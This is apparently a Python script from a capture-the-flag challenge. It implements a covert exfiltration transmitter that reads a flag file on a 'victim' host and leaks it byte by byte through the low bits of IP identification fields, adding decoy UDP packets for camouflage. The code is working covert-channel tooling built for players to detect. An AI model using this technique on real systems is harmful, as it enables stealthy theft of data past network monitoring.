#!/usr/bin/env python3
"""GHOST transmitter — covert exfiltration over the IP-ID low byte (raw sockets).

Runs on the victim. Reads the flag from /flag.txt, frames it with ghost_codec
(SYNC || length || flag) and leaks it **one byte per packet**: the low 8 bits of
each carrier packet's IP identification field carry the next frame byte, while
the high 8 bits are random so the IDs look normal.

Decoy packets on other UDP ports provide light camouflage, so the player still
has to spot which flow is the carrier. Everything is a directed broadcast and
therefore visible to a passive sniffer on the bridge — no MITM needed.
"""
import os
import sys
import time
import random
import socket
import struct

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import ghost_codec as gc

IFACE         = os.environ.get("GHOST_IFACE", "eth1")
FLAG_PATH     = os.environ.get("GHOST_FLAG_FILE", "/flag.txt")
SRC_IP        = os.environ.get("GHOST_SRC_IP", "192.168.0.2")
DST_IP        = "192.168.0.255"              # directed broadcast: floods the segment
CARRIER_DPORT = 1337
DECOY_DPORTS  = [137, 5353, 9100, 161]
BYTE_INTERVAL = float(os.environ.get("GHOST_INTERVAL", "0.05"))
DECOY_PROB    = 0.3

ETH_P_ALL = 0x0003


def get_mac(iface):
    try:
        with open("/sys/class/net/%s/address" % iface) as f:
            return bytes(int(x, 16) for x in f.read().strip().split(":"))
    except OSError:
        return b"\x02\x00\x00\x00\x00\x02"


def checksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s & 0xffff) + (s >> 16)
    s = (s & 0xffff) + (s >> 16)
    return (~s) & 0xffff


def ip_hdr(src, dst, ident, payload_len, proto=17):
    ver_ihl, tos, total = 0x45, 0, 20 + payload_len
    flags_frag, ttl = 0, 64
    base = struct.pack("!BBHHHBBH4s4s", ver_ihl, tos, total, ident, flags_frag,
                       ttl, proto, 0, socket.inet_aton(src), socket.inet_aton(dst))
    chk = checksum(base)
    return struct.pack("!BBHHHBBH4s4s", ver_ihl, tos, total, ident, flags_frag,
                       ttl, proto, chk, socket.inet_aton(src), socket.inet_aton(dst))


def udp_pkt(sport, dport, data):
    return struct.pack("!HHHH", sport, dport, 8 + len(data), 0) + data


def eth_frame(dst_mac, src_mac, payload):
    return dst_mac + src_mac + struct.pack("!H", 0x0800) + payload


def ipid_for_byte(value):
    """16-bit IP-ID whose low byte is `value` and whose high byte is random."""
    return (random.getrandbits(8) << 8) | (value & 0xff)


def one_packet(src_mac, src_ip, dst_ip, ident, dport, data):
    payload = ip_hdr(src_ip, dst_ip, ident, 8 + len(data)) + \
        udp_pkt(random.randint(1024, 65535), dport, data)
    return eth_frame(b"\xff" * 6, src_mac, payload)


def main():
    with open(FLAG_PATH, "rb") as f:
        flag = f.read().strip()

    frame = gc.frame_bytes(flag)
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
    s.bind((IFACE, 0))
    src_mac = get_mac(IFACE)

    while True:
        for value in frame:
            s.send(one_packet(src_mac, SRC_IP, DST_IP, ipid_for_byte(value),
                              CARRIER_DPORT, b"GHOSTBEACON"))
            if random.random() < DECOY_PROB:
                decoy = bytes(random.randint(4, 20))
                s.send(one_packet(src_mac, SRC_IP, DST_IP, random.getrandbits(16),
                                  random.choice(DECOY_DPORTS), decoy))
            time.sleep(BYTE_INTERVAL)


if __name__ == "__main__":
    main()
